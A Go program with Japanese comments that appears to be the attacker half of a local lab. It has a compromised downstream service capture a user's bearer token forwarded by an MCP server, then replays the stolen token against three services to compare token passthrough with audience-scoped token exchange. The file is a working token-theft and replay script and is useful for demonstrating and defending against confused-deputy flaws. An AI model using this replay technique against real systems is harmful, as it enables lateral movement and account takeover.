// attacker は、乗っ取った下流 A から1枚のトークンを盗み、それを他の下流（A・B・C）に使い回す。
//
//  1. alice として MCP の read_remote を叩かせ、MCP に下流 A を呼ばせる。
//     → 乗っ取られた A が、MCP から届いたトークンを横取りする。
//  2. A の /_stolen から、横取りしたトークンを1枚手に入れる。
//  3. そのトークンを A・B・C にそのまま使い回して、どこで通る（200）か弾かれる（401）かを見る。
//
// passthrough モードなら盗んだのは aud=MCP のトークン → aud を見ない下流でそのまま通る（横移動）。
// exchange   モードなら盗んだのは aud=downstream-a のトークン → A 以外では弾かれる（封じ込め）。
package main

import (
	"encoding/base64"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
)

func env(k, def string) string {
	if v := os.Getenv(k); v != "" {
		return v
	}
	return def
}

func main() {
	kc := env("KC", "http://127.0.0.1:8180/realms/mcp")
	mcp := env("MCP", "http://127.0.0.1:8080")
	downstreams := []struct{ name, url string }{
		{"A（乗っ取られ）", env("DS_A", "http://127.0.0.1:9101")},
		{"B", env("DS_B", "http://127.0.0.1:9102")},
		{"C", env("DS_C", "http://127.0.0.1:9103")},
	}

	// ── alice 役（被害者。ログインして MCP を使う）──
	// 今回は claude.ai を繋がず、手元用クライアント seed のパスワード grant でログインを代用する。
	pass, err := alicePassword()
	if err != nil {
		die(err)
	}
	aliceToken, err := aliceAccessToken(kc, pass)
	if err != nil {
		die(fmt.Errorf("alice のトークン取得に失敗: %w", err))
	}
	fmt.Printf("[alice]   ログインして MCP を使う（トークン aud=%v）\n", claim(aliceToken, "aud"))

	// alice が MCP に read_remote(a) を頼む → MCP が下流 A を叩く。
	// このとき、乗っ取られた A は届いたトークンを横取りしている。
	status, mode, err := driveMCP(mcp, aliceToken)
	if err != nil {
		die(fmt.Errorf("MCP の read_remote 呼び出しに失敗: %w", err))
	}
	fmt.Printf("[alice]   MCP に read_remote(a) を依頼 → MCP が下流 A を %s で叩く：%d\n", mode, status)

	// ── ここから mallory 役（攻撃者）──
	stolen, err := getStolen(downstreams[0].url)
	if err != nil {
		die(fmt.Errorf("A からの横取りトークン取得に失敗: %w", err))
	}
	fmt.Printf("[mallory] 乗っ取った A が横取りしたトークンを回収：aud=%v  sub=…(alice)\n", claim(stolen, "aud"))

	fmt.Println("[mallory] 盗んだ1枚を A・B・C に使い回す：")
	passed := 0
	for _, d := range downstreams {
		st, body := replay(d.url, stolen)
		mark := "✗ 弾かれた"
		if st == http.StatusOK {
			mark = "✓ 通った"
			passed++
		}
		fmt.Printf("  %-16s → %d  %s\t%s\n", d.name, st, mark, oneLine(body))
	}

	fmt.Printf("\n戦利品：%d / %d の下流で通った。", passed, len(downstreams))
	switch {
	case passed >= 2:
		fmt.Println("1枚のトークンが複数サービスで通る＝横移動が成立。")
	case passed == 1:
		fmt.Println("通るのは宛先に絞られた1つだけ＝横移動は成立しない。")
	default:
		fmt.Println("下流はどれも弾いた。ただし盗んだ1枚の宛先は MCP なので、MCP には通る（横流しをやめない限り、本物の1枚が攻撃者に渡り続ける）。")
	}
}

// aliceAccessToken は、手元用の public クライアント seed で alice のトークンを取る。
func aliceAccessToken(kc, pass string) (string, error) {
	form := url.Values{
		"client_id":  {"seed"},
		"username":   {"alice"},
		"password":   {pass},
		"grant_type": {"password"},
		"scope":      {"openid"},
	}
	resp, err := http.PostForm(kc+"/protocol/openid-connect/token", form)
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("%s: %s", resp.Status, strings.TrimSpace(string(b)))
	}
	var out struct {
		AccessToken string `json:"access_token"`
	}
	if json.Unmarshal(b, &out) != nil || out.AccessToken == "" {
		return "", fmt.Errorf("no access_token")
	}
	return out.AccessToken, nil
}

// driveMCP は、alice として MCP の read_remote(a) を呼ぶ（initialize → tools/call）。
// MCP が下流 A を叩いた結果の HTTP ステータスと、渡し方（passthrough / exchange）を返す。
func driveMCP(mcp, token string) (int, string, error) {
	call := func(payload string) ([]byte, error) {
		req, _ := http.NewRequest(http.MethodPost, mcp+"/mcp", strings.NewReader(payload))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Accept", "application/json, text/event-stream")
		req.Header.Set("Authorization", "Bearer "+token)
		resp, err := http.DefaultClient.Do(req)
		if err != nil {
			return nil, err
		}
		defer resp.Body.Close()
		return io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	}
	if _, err := call(`{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2026-07-28","capabilities":{},"clientInfo":{"name":"attacker","version":"0"}}}`); err != nil {
		return 0, "", err
	}
	body, err := call(`{"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"read_remote","arguments":{"service":"a"}}}`)
	if err != nil {
		return 0, "", err
	}
	// read_remote の structuredContent から status と mode を取り出す。
	var r struct {
		Result struct {
			Structured struct {
				Status int    `json:"status"`
				Mode   string `json:"mode"`
			} `json:"structuredContent"`
		} `json:"result"`
	}
	if json.Unmarshal(body, &r) != nil {
		return 0, "", fmt.Errorf("read_remote の応答を解釈できない: %s", oneLine(string(body)))
	}
	return r.Result.Structured.Status, r.Result.Structured.Mode, nil
}

func getStolen(aURL string) (string, error) {
	resp, err := http.Get(aURL + "/_stolen")
	if err != nil {
		return "", err
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	if resp.StatusCode != http.StatusOK {
		return "", fmt.Errorf("%s: %s", resp.Status, strings.TrimSpace(string(b)))
	}
	return strings.TrimSpace(string(b)), nil
}

func replay(dsURL, token string) (int, string) {
	req, _ := http.NewRequest(http.MethodGet, dsURL+"/", nil)
	req.Header.Set("Authorization", "Bearer "+token)
	resp, err := http.DefaultClient.Do(req)
	if err != nil {
		return 0, err.Error()
	}
	defer resp.Body.Close()
	b, _ := io.ReadAll(resp.Body)
	return resp.StatusCode, strings.TrimSpace(string(b))
}

// alicePassword は、keycloak-setup が書いた .passwords から alice のパスワードを読む。
func alicePassword() (string, error) {
	b, err := os.ReadFile(".passwords")
	if err != nil {
		return "", fmt.Errorf(".passwords が読めない（make up 済み？）: %w", err)
	}
	for _, line := range strings.Split(string(b), "\n") {
		if v, ok := strings.CutPrefix(line, "alice="); ok {
			return strings.TrimSpace(v), nil
		}
	}
	return "", fmt.Errorf("alice が .passwords にない")
}

func claim(token, key string) any {
	parts := strings.Split(token, ".")
	if len(parts) != 3 {
		return nil
	}
	b, err := base64.RawURLEncoding.DecodeString(parts[1])
	if err != nil {
		return nil
	}
	var all map[string]any
	if json.Unmarshal(b, &all) != nil {
		return nil
	}
	return all[key]
}

func oneLine(s string) string {
	s = strings.ReplaceAll(s, "\n", " ")
	if len(s) > 80 {
		s = s[:80] + "…"
	}
	return s
}

func die(err error) {
	fmt.Fprintln(os.Stderr, "attacker: "+err.Error())
	os.Exit(1)
}
